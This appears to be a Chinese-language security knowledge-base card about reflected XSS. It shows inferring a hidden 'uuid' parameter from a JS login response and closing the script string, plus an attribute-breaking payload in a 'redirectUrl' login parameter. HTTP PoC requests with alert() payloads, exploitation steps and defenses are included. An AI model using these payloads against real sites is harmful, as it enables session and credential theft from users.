---
id: web-generic-xss-hidden-param-js-response-uuid-reflection
title: 从 JS 响应字段反推隐藏参数：uuid 参数闭合脚本字符串的反射型 XSS（含 redirectUrl 登录跳转）
type: scenario
domain: web
path: web/generic/xss
technique: hidden-param-js-response-inference-xss
tags:
- xss
- reflected
- hidden-parameter
- jsonp
- javascript
- login
- fuzzing
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V915
  verified_at: '2026-11-17T17:37:39+08:00'
  notes: 已对照原文与图片03/04核对：jslogin响应window.QRLogin.uuid、uuid=test123"; alert(1); var a = " 闭合及返回体与原文逐字一致；redirectUrl=2333'\"><img src=1 onerror=alert('test')> 与原文一致且图04弹窗test。dedup报告无duplicate，与path-segment等卡为不同触发面。未验证点：未实机复现
url: /docs/web/generic/xss/web-generic-xss-hidden-param-js-response-uuid-reflection/
draft: false
kb_aliases:
- 隐藏参数 FUZZ
- uuid 参数 XSS
- QRLogin XSS
- redirectUrl 反射型 XSS
- 响应包反推参数
---

## 一句话结论

当接口响应里出现 `window.QRLogin.uuid = "..."` 这类字段时，说明服务端大概率仍接受已从前端隐藏的 `uuid` 参数；直接传入 `uuid=test123"; alert(1); var a = "` 就能闭合 JS 字符串并执行脚本，构成反射型 XSS；登录/跳转流程中的 `redirectUrl`、`redirect_uri` 等参数同理，可用 `'"><img src=1 onerror=alert(1)>` 闭合属性触发。

## 原理

- **隐藏不等于删除**：产品为了「安全」把某参数的输入框/前端调用去掉，但后端代码仍在读取该参数，参数名往往能从响应字段（`QRLogin.uuid`）、JS 源码、HTML hidden input 或历史接口中反推出来。
- **JS/脚本响应是字符串拼接点**：服务端用 `window.QRLogin.uuid = "` + 参数值 + `";` 拼接返回，未做 JS 字符串转义时，攻击者用 `"` 闭合字符串、`;` 结束语句即可注入任意 JS。环境把该接口作为 `<script src>` 加载或在登录页内联使用时，脚本在站点源下执行。
- **为什么 Content-Type 不是障碍**：若响应被页面以 `<script>` 引用，`text/javascript` 正是执行条件；若是直接访问的脚本响应，也可通过构造页面用 `<script src>` 加载后触发。
- **登录跳转参数的属性闭合**：`redirectUrl`/`redirect_uri` 被写进 `href`、`location`、隐藏表单或 `value` 属性时，用 `'">` 闭合属性再注入 `<img onerror>`，是登录页最常见的反射点之一。
- **危害**：读取非 HttpOnly 的会话 Cookie、在登录页伪造表单窃取凭据、以受害者身份发起请求；无需登录即可投递链接。

## 触发条件

- 存在把请求参数原样拼进 JS 字符串、HTML 属性或页面的接口；响应可被浏览器以 HTML/JS 执行。
- 参数未做 JS 字符串/HTML 属性转义，或过滤只覆盖显式参数名而遗漏隐藏参数。
- 无 CSP 阻止内联脚本/事件处理器。

## 利用步骤

1. 抓取登录/业务接口响应，寻找 `window.Xxx.yyy = "值"`、隐藏 input、`callback(...)` 等结构，反推服务端参数名（如 `uuid`、`redirectUrl`）。
2. 给该参数传入探测值（如 `test`），确认值会出现在响应对应位置。
3. 用闭合 payload：JS 字符串上下文用 `test123"; alert(1); var a = "`；HTML 属性上下文用 `2333'"><img src=1 onerror=alert('test')>`。
4. 在浏览器访问构造的 URL（或作为 `<script src>` 引用的页面），确认弹窗。
5. 替换为窃取 Cookie/凭据或发起后台请求的 payload，诱导已登录用户触发。

## PoC

响应反推隐藏参数：

```http
GET /jslogin?appid=wx782c26e4c19acffb&redirect_uri=https://web.example.com/cb&fun=new&lang=en_GB HTTP/1.1
Host: login.example.com

HTTP/1.1 200 OK
Content-Type: text/javascript

window.QRLogin.code = 200; window.QRLogin.uuid = "Ia1oZupJlg==";
```

注入闭合：

```http
GET /jslogin?...&uuid=test123";%20alert(1);%20var%20a%20=%20" HTTP/1.1
Host: login.example.com
```

返回：

```javascript
window.QRLogin.code = 200; window.QRLogin.uuid = "test123"; alert(1); var a = "";
```

登录跳转参数属性闭合：

```http
GET /login2/login.jsp?redirectUrl=2333'"><img src=1 onerror=alert('test')> HTTP/1.1
Host: target
```

## 变体与关联

- 变体（callback/JSONP 参数反射）：重复回调参数或脚本回调名未校验，如 [[web-generic-xss-hpp-duplicate-callback-param-script-reflection]]、[[web-generic-xss-document-write-script-src-param-jsonp]]。
- 变体（hidden input 反推）：从 HTML 隐藏字段发现废弃参数，如 [[web-generic-xss-zzcms-uploadimg-form-get-hidden-input-reflection]]。
- 变体（SPA 接口参数重建）：从打包 JS 的 chunk 中还原后端参数名清单，属于同类「从输出反推输入」的侦察思路。
- 边界：严格 JS 转义（`\`、`"`、换行全部转义）时闭合失败；CSP `script-src` 不含 `unsafe-inline`/`unsafe-eval` 时内联载荷被拦；响应只被 `fetch().text()` 当数据处理时不执行。

## 检测与防御

- 检测：对登录/回调接口做参数名与特殊字符（`"`、`'`、`</script>`、`">`）fuzz，观察响应变化；关注 JS 响应中直接拼接请求参数的服务端模板。
- 防御：按输出上下文编码（JS 字符串用 JSON 编码/`JSON.stringify`，HTML 属性用实体编码）；删除后端无用的历史参数；严格 CSP 与 `Content-Type: application/json`（避免脚本执行）。
- 加固：登录跳转参数采用白名单映射（如仅允许已注册的相对路径），禁止携带任意 URL 与标签字符。
